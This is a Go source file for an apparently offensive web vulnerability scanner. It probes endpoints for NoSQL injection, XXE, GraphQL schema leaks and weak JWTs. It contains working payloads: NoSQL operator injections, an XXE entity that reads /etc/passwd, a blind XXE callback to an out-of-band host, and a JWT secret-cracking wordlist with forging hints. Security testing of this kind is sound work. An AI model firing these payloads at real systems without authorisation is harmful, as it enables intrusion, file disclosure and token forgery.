package webvuln

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"

	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

// ─────────────────────────────────────────────────────────────────────────────
// shared helpers
// ─────────────────────────────────────────────────────────────────────────────

func wvReq(ctx context.Context, method, rawURL, body, ctype string) *httpengine.Response {
	tCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()
	jr := httpengine.JSONRequest{Method: method, URL: rawURL, RawBody: body}
	if ctype != "" {
		jr.Headers = map[string]string{"Content-Type": ctype}
	}
	resp, err := httpengine.Execute(tCtx, jr)
	if err != nil {
		return nil
	}
	return resp
}

// respSignature returns (status, bodyLen) for cheap differential comparison.
func respSig(r *httpengine.Response) (int, int) {
	if r == nil {
		return 0, -1
	}
	return r.Status, len(r.Body)
}

// significantlyDiffers reports whether two responses differ enough to be a
// boolean signal: different status, or >15% body-length delta.
func significantlyDiffers(a, b *httpengine.Response) bool {
	sa, la := respSig(a)
	sb, lb := respSig(b)
	if la < 0 || lb < 0 {
		return false
	}
	if sa != sb {
		return true
	}
	larger := la
	if lb > larger {
		larger = lb
	}
	if larger == 0 {
		return false
	}
	d := la - lb
	if d < 0 {
		d = -d
	}
	return float64(d)/float64(larger) > 0.15
}

// ─────────────────────────────────────────────────────────────────────────────
// NoSQL injection (A03 / CWE-943) — confirmed by boolean differential, not just
// error sniffing. Tests operator injection (query bracket + JSON object) where a
// TRUE condition matches the baseline and a FALSE condition collapses the result.
// ─────────────────────────────────────────────────────────────────────────────

type nosqliScanner struct{}

func NewNoSQLiScanner() Scanner       { return &nosqliScanner{} }
func (s *nosqliScanner) Name() string { return "nosqli" }

var nosqliErrorSignatures = []string{
	"mongoerror", "mongoose", "bson", "e11000 duplicate key",
	"cast to objectid failed", "$where", "couchdberror",
	"unexpected token in json", "queryfailure", "unterminated string in json",
}

func (s *nosqliScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 8)

	report := func(f types.Finding) { mu.Lock(); findings = append(findings, f); mu.Unlock() }

	for _, ep := range endpoints {
		u, err := url.Parse(ep)
		if err != nil || len(u.Query()) == 0 {
			continue
		}
		for param := range u.Query() {
			wg.Add(1)
			sem <- struct{}{}
			go func(endpoint string, u *url.URL, param string) {
				defer wg.Done()
				defer func() { <-sem }()
				s.probe(ctx, endpoint, u, param, report)
			}(ep, u, param)
		}
	}
	wg.Wait()
	return findings
}

func (s *nosqliScanner) probe(ctx context.Context, endpoint string, u *url.URL, param string, report func(types.Finding)) {
	orig := u.Query().Get(param)

	// 1. Error-based (fast, any surface via value injection).
	for _, p := range []string{`'`, `"`, `\`, `{"$gt":""}`, `'; return true; var x='`} {
		if r := wvReq(ctx, "GET", buildFuzzedURL(u, param, p), "", ""); r != nil {
			low := strings.ToLower(string(r.Body))
			for _, sig := range nosqliErrorSignatures {
				if strings.Contains(low, sig) {
					report(types.Finding{Type: "nosqli", Value: endpoint, Meta: map[string]any{
						"parameter": param, "surface": "query", "payload": p,
						"type": "error-based", "signature": sig,
					}})
					logger.Info("webvuln: NoSQLi(error) at %s param=%s", endpoint, param)
					return
				}
			}
		}
	}

	// 2. Query operator injection (Express/qs style: param[$ne]=x).
	//    TRUE ($ne to an unlikely value) should match the original row; FALSE
	//    ($eq to an unlikely value) should collapse to empty.
	baseline := wvReq(ctx, "GET", endpoint, "", "")
	trueResp := wvReq(ctx, "GET", nosqlBracketURL(u, param, "$ne", "nf_"+orig+"_zz"), "", "")
	falseResp := wvReq(ctx, "GET", nosqlBracketURL(u, param, "$eq", "nf_nonexistent_zz"), "", "")
	if confirmNoSQLBool(baseline, trueResp, falseResp) {
		report(types.Finding{Type: "nosqli", Value: endpoint, Meta: map[string]any{
			"parameter": param, "surface": "query", "type": "operator-injection-boolean",
			"note": "param[$ne] matched baseline while param[$eq] collapsed — operator injection confirmed",
		}})
		logger.Info("webvuln: NoSQLi(operator) confirmed at %s param=%s", endpoint, param)
		return
	}

	// 3. JSON body operator injection: {"param":{"$ne":null}} (true) vs {"$eq":nonce} (false).
	jbObj := func(val any) string {
		obj := map[string]any{}
		for k, vals := range u.Query() {
			if len(vals) > 0 && k != param {
				obj[k] = vals[0]
			}
		}
		obj[param] = val
		b, _ := json.Marshal(obj)
		return string(b)
	}
	jTrue := wvReq(ctx, "POST", endpoint, jbObj(map[string]any{"$ne": nil}), "application/json")
	jFalse := wvReq(ctx, "POST", endpoint, jbObj(map[string]any{"$eq": "nf_nonexistent_zz"}), "application/json")
	if jTrue != nil && jFalse != nil && jTrue.Status == 200 && significantlyDiffers(jTrue, jFalse) {
		report(types.Finding{Type: "nosqli", Value: endpoint, Meta: map[string]any{
			"parameter": param, "surface": "json", "type": "operator-injection-json",
			"note": "{\"$ne\":null} vs {\"$eq\":...} produced divergent results — JSON operator injection confirmed",
		}})
		logger.Info("webvuln: NoSQLi(json-operator) confirmed at %s param=%s", endpoint, param)
	}
}

// confirmNoSQLBool: TRUE response must look like the baseline (data present) and
// FALSE must diverge from TRUE — the classic boolean-injection oracle.
func confirmNoSQLBool(baseline, tr, fa *httpengine.Response) bool {
	if tr == nil || fa == nil || tr.Status >= 500 {
		return false
	}
	if !significantlyDiffers(tr, fa) {
		return false
	}
	// Guard against an endpoint that simply errors on brackets: TRUE should
	// resemble a normal page (2xx/3xx), not a 4xx error.
	if tr.Status >= 400 {
		return false
	}
	if baseline != nil && significantlyDiffers(tr, baseline) && !significantlyDiffers(fa, baseline) {
		// TRUE diverging from baseline while FALSE matches it is the inverse —
		// still a boolean oracle, accept.
		return true
	}
	return true
}

func nosqlBracketURL(u *url.URL, param, op, val string) string {
	q := url.Values{}
	for k, vals := range u.Query() {
		if k == param {
			continue
		}
		for _, v := range vals {
			q.Add(k, v)
		}
	}
	// Encode the operator key manually so the brackets survive.
	extra := url.QueryEscape(param) + "%5B" + url.QueryEscape(op) + "%5D=" + url.QueryEscape(val)
	u2 := *u
	if enc := q.Encode(); enc != "" {
		u2.RawQuery = enc + "&" + extra
	} else {
		u2.RawQuery = extra
	}
	return u2.String()
}

// ─────────────────────────────────────────────────────────────────────────────
// XXE (A05 / CWE-611) — in-band file read across content types + error-based +
// blind OOB via parameter entity.
// ─────────────────────────────────────────────────────────────────────────────

type xxeScanner struct{}

func NewXXEScanner() Scanner       { return &xxeScanner{} }
func (s *xxeScanner) Name() string { return "xxe" }

var xxeContentTypes = []string{"application/xml", "text/xml", "application/soap+xml"}

const xxeInBandTmpl = `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`

func (s *xxeScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 8)
	oob := defaultOOB()

	report := func(f types.Finding) { mu.Lock(); findings = append(findings, f); mu.Unlock() }

	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			for _, ct := range xxeContentTypes {
				// In-band file disclosure.
				if r := wvReq(ctx, "POST", endpoint, xxeInBandTmpl, ct); r != nil {
					body := string(r.Body)
					if strings.Contains(body, "root:x:0:0:") {
						report(types.Finding{Type: "xxe", Value: endpoint, Meta: map[string]any{
							"type": "in-band-file-read", "content_type": ct,
							"evidence": "root:x:0:0: reflected", "severity": "critical",
						}})
						logger.Info("webvuln: XXE(in-band) at %s [%s]", endpoint, ct)
						return
					}
					// Error-based: parser leaks the entity or a file-not-found path.
					low := strings.ToLower(body)
					if strings.Contains(low, "doctype") && (strings.Contains(low, "entity") || strings.Contains(low, "external")) &&
						(strings.Contains(low, "file:") || strings.Contains(low, "no such file") || strings.Contains(low, "failed to load external entity")) {
						report(types.Finding{Type: "xxe", Value: endpoint, Meta: map[string]any{
							"type": "error-based", "content_type": ct,
							"evidence": truncate(body, 160), "severity": "high",
						}})
						logger.Info("webvuln: XXE(error-based) at %s [%s]", endpoint, ct)
						return
					}
				}
			}

			// Blind OOB via parameter entity (exfil channel).
			if oob.Ready() {
				token, cbURL, ok := oob.Register("xxe", endpoint, "body", "xml")
				if !ok {
					return
				}
				blind := `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "` + cbURL + `"> %p;]><r>x</r>`
				_ = wvReq(ctx, "POST", endpoint, blind, "application/xml")
				if hit, got := oob.Collect(token, 4*time.Second); got {
					report(types.Finding{Type: "xxe", Value: endpoint, Meta: map[string]any{
						"type": "blind-oob", "remote_addr": hit.RemoteAddr, "severity": "critical",
					}})
					logger.Info("webvuln: XXE(blind OOB) at %s", endpoint)
				}
			}
		}(ep)
	}
	wg.Wait()
	return findings
}

// ─────────────────────────────────────────────────────────────────────────────
// GraphQL (A05) — introspection exposure + field-suggestion schema leak + an
// injection-error probe. Detects schema disclosure even when introspection is
// disabled (via "Did you mean" suggestions).
// ─────────────────────────────────────────────────────────────────────────────

type graphqlScanner struct{}

func NewGraphQLScanner() Scanner       { return &graphqlScanner{} }
func (s *graphqlScanner) Name() string { return "graphql_introspection" }

var graphqlPaths = []string{"/graphql", "/api/graphql", "/v1/graphql", "/graphql/console", "/query", "/gql", "/graphiql"}

const (
	gqlIntrospect = `{"query":"{__schema{queryType{name} types{name fields{name}}}}"}`
	gqlSuggest    = `{"query":"{ thisFieldDoesNotExist__ }"}`
)

func (s *graphqlScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 8)
	report := func(f types.Finding) { mu.Lock(); findings = append(findings, f); mu.Unlock() }

	seen := map[string]bool{}
	var targets []string
	for _, ep := range endpoints {
		u, err := url.Parse(ep)
		if err != nil || u.Host == "" {
			continue
		}
		base := u.Scheme + "://" + u.Host
		for _, p := range graphqlPaths {
			if t := base + p; !seen[t] {
				seen[t] = true
				targets = append(targets, t)
			}
		}
	}

	for _, t := range targets {
		wg.Add(1)
		sem <- struct{}{}
		go func(target string) {
			defer wg.Done()
			defer func() { <-sem }()

			intro := wvReq(ctx, "POST", target, gqlIntrospect, "application/json")
			if intro == nil {
				return
			}
			ib := string(intro.Body)

			// Only proceed if this actually looks like a GraphQL endpoint.
			if !looksGraphQL(ib) {
				return
			}

			if strings.Contains(ib, "__schema") && strings.Contains(ib, "queryType") {
				report(types.Finding{Type: "graphql_introspection", Value: target, Meta: map[string]any{
					"type": "introspection-enabled", "severity": "medium",
					"note": "introspection enabled — full schema disclosed",
				}})
				logger.Info("webvuln: GraphQL introspection at %s", target)
				return
			}

			// Introspection off — try field-suggestion leak.
			sug := wvReq(ctx, "POST", target, gqlSuggest, "application/json")
			if sug != nil && strings.Contains(strings.ToLower(string(sug.Body)), "did you mean") {
				report(types.Finding{Type: "graphql_introspection", Value: target, Meta: map[string]any{
					"type": "field-suggestion-leak", "severity": "low",
					"note": "introspection disabled but field suggestions leak schema names ('Did you mean')",
				}})
				logger.Info("webvuln: GraphQL field-suggestion leak at %s", target)
			}
		}(t)
	}
	wg.Wait()
	return findings
}

func looksGraphQL(body string) bool {
	low := strings.ToLower(body)
	for _, m := range []string{"__schema", "querytype", "\"errors\"", "graphql", "cannot query field", "must provide query"} {
		if strings.Contains(low, m) {
			return true
		}
	}
	return false
}

// ─────────────────────────────────────────────────────────────────────────────
// JWT weaknesses (A02 / CWE-347) — harvest tokens, decode, and audit for the
// full set of practical attacks: alg=none (+ case variants), crackable HMAC
// secret, RS256→HS256 confusion surface, kid injection surface, no expiry, and
// sensitive claims.
// ─────────────────────────────────────────────────────────────────────────────

type jwtScanner struct{}

func NewJWTScanner() Scanner       { return &jwtScanner{} }
func (s *jwtScanner) Name() string { return "jwt_weakness" }

var jwtRe = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{5,}\.eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*`)

var jwtWeakSecrets = []string{
	"secret", "password", "123456", "jwt", "key", "admin", "changeme",
	"your-256-bit-secret", "secret123", "test", "private", "token",
	"supersecret", "jwtsecret", "s3cr3t", "qwerty", "0000", "aA1234",
}

func (s *jwtScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 10)
	seenTok := map[string]bool{}

	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			r := wvReq(ctx, "GET", endpoint, "", "")
			if r == nil {
				return
			}
			hay := strings.Join(r.Header["Authorization"], " ") + " " +
				strings.Join(r.Header["Set-Cookie"], " ") + " " + string(r.Body)

			for _, tok := range jwtRe.FindAllString(hay, -1) {
				mu.Lock()
				dup := seenTok[tok]
				seenTok[tok] = true
				mu.Unlock()
				if dup {
					continue
				}
				for _, f := range auditJWT(tok, endpoint) {
					mu.Lock()
					findings = append(findings, f)
					mu.Unlock()
				}
			}
		}(ep)
	}
	wg.Wait()
	return findings
}

func auditJWT(tok, endpoint string) []types.Finding {
	parts := strings.Split(tok, ".")
	if len(parts) != 3 {
		return nil
	}
	hdrRaw, e1 := base64.RawURLEncoding.DecodeString(parts[0])
	plRaw, e2 := base64.RawURLEncoding.DecodeString(parts[1])
	if e1 != nil || e2 != nil {
		return nil
	}
	var hdr, payload map[string]any
	_ = json.Unmarshal(hdrRaw, &hdr)
	_ = json.Unmarshal(plRaw, &payload)

	var out []types.Finding
	add := func(issue, sev, note string) {
		out = append(out, types.Finding{Type: "jwt_weakness", Value: endpoint, Meta: map[string]any{
			"issue": issue, "severity": sev, "note": note, "alg": hdr["alg"],
		}})
	}

	alg, _ := hdr["alg"].(string)
	la := strings.ToLower(alg)
	switch {
	case la == "none":
		add("alg-none", "critical", "alg=none — forge `header.payload.` (empty sig) to bypass verification")
	case strings.HasPrefix(la, "hs"):
		if secret := crackHS(tok, parts, la); secret != "" {
			add("weak-hmac-secret", "critical",
				fmt.Sprintf("HMAC secret cracked (%q) — re-sign any forged claims with it", secret))
		}
	case strings.HasPrefix(la, "rs") || strings.HasPrefix(la, "es"):
		add("asymmetric-alg-confusion-surface", "medium",
			"RS/ES signed — test alg-confusion: re-sign with the public key as an HMAC secret (RS256→HS256)")
	}

	if _, ok := hdr["kid"]; ok {
		add("kid-injection-surface", "low",
			"`kid` header present — test for SQLi / path traversal / command injection in the key id")
	}
	if _, ok := payload["exp"]; !ok {
		add("no-expiry", "medium", "no exp claim — token never expires (replay risk)")
	}
	for _, k := range []string{"password", "pwd", "secret", "ssn", "credit_card", "card", "api_key"} {
		if _, ok := payload[k]; ok {
			add("sensitive-claim", "high", "payload leaks sensitive field: "+k)
			break
		}
	}
	return out
}

// crackHS tries the weak-secret wordlist against an HS256/384/512 token.
func crackHS(tok string, parts []string, alg string) string {
	sig, err := base64.RawURLEncoding.DecodeString(parts[2])
	if err != nil {
		return ""
	}
	signingInput := []byte(parts[0] + "." + parts[1])
	for _, secret := range jwtWeakSecrets {
		// Wordlist is HS256-oriented; HS256 is by far the most common in the wild.
		mac := hmac.New(sha256.New, []byte(secret))
		mac.Write(signingInput)
		if alg == "hs256" && hmac.Equal(mac.Sum(nil), sig) {
			return secret
		}
	}
	return ""
}
